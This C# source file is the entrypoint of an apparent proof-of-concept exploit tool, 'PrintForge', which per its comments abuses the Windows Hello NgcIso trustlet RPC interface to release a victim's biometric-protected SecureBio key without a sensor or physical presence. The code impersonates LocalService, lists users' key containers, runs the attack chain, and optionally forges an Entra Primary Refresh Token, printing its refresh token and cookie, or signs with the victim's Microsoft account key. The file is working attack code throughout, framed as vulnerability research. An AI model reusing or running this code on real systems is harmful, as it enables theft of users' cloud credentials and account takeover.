using CommandLine;
using PrintForge.Support;
using System;

namespace PrintForge {

    //  PrintForge PoC entrypoint.  Proves VULN-PASS2.md Finding E: a victim's
    //  Windows Hello SEK is released with no BioIso, no sensor, no WbioSrvc and
    //  no physical presence, purely by driving the NgcIso trustlet RPC surface.
    internal static class Program {

        static int Main(string[] args) {
            return Parser.Default.ParseArguments<Options, InfoOptions>(args)
                .MapResult(
                    (Options o)     => Run(o),
                    (InfoOptions o) => RunInfo(o),
                    _               => 2);
        }

        static string Trunc(string s, int n)
            => string.IsNullOrEmpty(s) ? "(none)" : (s.Length <= n ? s : s.Substring(0, n) + "..");

        //  Prove the released SEK can exercise a victim key: build its vtl0 TPM
        //  blob, SignHash a test digest on the minted ticket, verify against the
        //  key's public cert.  Used for keys whose cloud protocol we don't
        //  implement (MSA) — the signing capability is the point.
        static void ProveSign(Attack.ForgeChain chain, Guid victimGuid, Support.NgcKeyInfo key, string label) {
            Console.WriteLine($"[*] {"SIGN",-5} {"Key",-30} : {key.Name}  ({key.Algorithm}, {key.CacheType})");
            var signer = new Attack.KeySigner(chain.Ngc, chain.AttackerCtx,
                chain.BioCacheTicket, chain.BioTxTicket, victimGuid);
            var vtl0 = signer.BuildVtl0Blob(key);
            Console.WriteLine($"[*] {"SIGN",-5} {"vtl0 TPM blob",-30} : {vtl0.Length} B");
            var data = System.Text.Encoding.UTF8.GetBytes("PrintForge proof-of-use " + DateTime.UtcNow.Ticks);
            var sig = signer.SignData(key, data, vtl0);
            Console.WriteLine($"[*] {"SIGN",-5} {"SignHash (minted ticket)",-30} : {sig.Length} B signature");
            var bad = Attack.KeySigner.Verify(key, data, sig);
            Console.WriteLine();
            if (bad == null)
                Console.WriteLine($"[+] {label} key signed and verified against its cert — the released SEK\n"
                                + "    gives full use of the victim's cloud key.  (MSA token protocol not implemented.)");
            else
                Console.Error.WriteLine($"[!] {label} sign proof failed verification: {bad}");
        }

        static int RunInfo(InfoOptions _) {
            try {
                Impersonation.EnableDebugAndImpersonate();

                var rows = new System.Collections.Generic.List<Support.ContainerInfo>(
                    Support.VictimArtefacts.EnumerateAll());

                Console.WriteLine("Ngc containers under %WINDIR%\\ServiceProfiles\\LocalService\\...\\Ngc:");
                Console.WriteLine();

                if (rows.Count == 0) { Console.WriteLine("  (no containers found)"); return 0; }

                const string hBio = "BIO", hUser = "USER", hSid = "SID", hCont = "CONTAINER";
                int wUser = hUser.Length, wSid = hSid.Length, wCont = hCont.Length;
                foreach (var r in rows) {
                    if (r.OwnerName.Length                 > wUser) wUser = r.OwnerName.Length;
                    if (r.Sid.Length                       > wSid)  wSid  = r.Sid.Length;
                    if (r.ContainerId.ToString("B").Length > wCont) wCont = r.ContainerId.ToString("B").Length;
                }

                string Fmt(string bio, string user, string sid, string cont) =>
                    $"  {bio,-3}  {user.PadRight(wUser)}  {sid.PadRight(wSid)}  {cont.PadRight(wCont)}";

                Console.WriteLine(Fmt(hBio, hUser, hSid, hCont));
                Console.WriteLine(Fmt(new string('-', 3), new string('-', wUser),
                                      new string('-', wSid), new string('-', wCont)));
                foreach (var r in rows)
                    Console.WriteLine(Fmt(r.HasSecureBio ? "yes" : "no",
                                          r.OwnerName, r.Sid, r.ContainerId.ToString("B")));

                Console.WriteLine();
                Console.WriteLine("Pass a container with BIO=yes to `attack --victim-container`.");
                return 0;
            } catch (Exception ex) {
                Console.Error.WriteLine("[!] info failed: " + ex.Message);
                return 2;
            }
        }

        static int Run(Options opts) {

            Console.WriteLine("+------------------------------------------------------------+");
            Console.WriteLine("|  PrintForge - SecureBio SEK release without BioIso          |");
            Console.WriteLine("+------------------------------------------------------------+");
            Console.WriteLine();

            Attack.ForgeChain chain = null;
            try {
                Impersonation.EnableDebugAndImpersonate();

                if (!Guid.TryParse(opts.VictimContainerGuid, out var victimGuid))
                    throw new ArgumentException(
                        $"--victim-container must be a GUID, got '{opts.VictimContainerGuid}'.");

                var victim = VictimArtefacts.LoadFromDisk(victimGuid);
                Console.WriteLine($"[*] Victim: {victim.OwnerName}  ({victim.Sid})");
                Console.WriteLine($"    container: {victim.ContainerId:B}");
                Console.WriteLine($"    SEK CBOR : {victim.SecureBioSecretStoreCbor.Length} bytes");
                Console.WriteLine();

                //  All NgcIso RPC runs under LocalService, and the endpoint
                //  captures the caller token at BIND time — so the client must
                //  be constructed (it connects in its ctor) while impersonating
                //  LocalService, not just called under it.
                using (Impersonation.As("LocalService")) {
                    chain = new Attack.ForgeChain(opts, victim);
                    chain.Run();
                }

                if (!chain.Succeeded) {
                    Console.WriteLine();
                    Console.WriteLine("[-] SecureBio auth did not return success — see the 8/8 status above.");
                    return 1;
                }

                Console.WriteLine();
                Console.WriteLine("[+] Finding E proven.  NgcIso accepted a SecureBio authorisation");
                Console.WriteLine($"    it signed itself and released {victim.OwnerName}'s SEK into an");
                Console.WriteLine("    attacker-owned container.  BioIso, the sensor and WbioSrvc were");
                Console.WriteLine("    never involved.");

                //  Optional: exercise a cloud key with the released SEK.  An
                //  Entra (login.windows.net) key → full PRT flow.  An MSA
                //  (login.live.com) key → prove we can sign with it (MSA's
                //  cloud token protocol differs and isn't implemented).
                if (opts.Prt) {
                    Console.WriteLine();
                    try {
                        var entra = Support.EntraKeyLocator.FindByPrefix(victimGuid, Support.EntraKeyLocator.EntraPrefix);
                        if (entra != null) {
                            var prt = new Attack.EntraPrtForge(
                                chain.Ngc, chain.AttackerCtx,
                                chain.BioCacheTicket, chain.BioTxTicket, victimGuid, entra);
                            prt.Run();

                            if (!string.IsNullOrEmpty(opts.PrtOut) && prt.Prt != null)
                                System.IO.File.WriteAllText(opts.PrtOut, prt.Prt);

                            Console.WriteLine();
                            Console.WriteLine($"[+] PRT obtained for {prt.Key.Email}.");
                            Console.WriteLine($"    refresh_token : {Trunc(prt.RefreshToken, 48)}");
                            if (prt.PrtCookie != null)
                                Console.WriteLine($"    PRT cookie    : {Trunc(prt.PrtCookie, 48)}");
                            if (!string.IsNullOrEmpty(opts.PrtOut))
                                Console.WriteLine($"    raw PRT JSON  : {opts.PrtOut}");
                        } else {
                            var msa = Support.EntraKeyLocator.FindByPrefix(victimGuid, Support.EntraKeyLocator.MsaPrefix);
                            if (msa != null)
                                ProveSign(chain, victimGuid, msa, "MSA (login.live.com)");
                            else
                                Console.Error.WriteLine("[!] No Entra or MSA cloud key found in the victim's container.");
                        }
                    } catch (Exception ex) {
                        Console.Error.WriteLine("[!] PRT step failed: " + ex.Message);
                        if (opts.Verbose) Console.Error.WriteLine(ex);
                    }
                }

                using (Impersonation.As("LocalService"))
                    chain.Cleanup();
                return 0;

            } catch (Exception ex) {
                Console.Error.WriteLine();
                Console.Error.WriteLine("[!] PrintForge failed: " + ex.Message);
                if (opts.Verbose) Console.Error.WriteLine(ex);
                try { chain?.EmergencyDispose(); } catch { }
                return 2;
            }
        }
    }
}
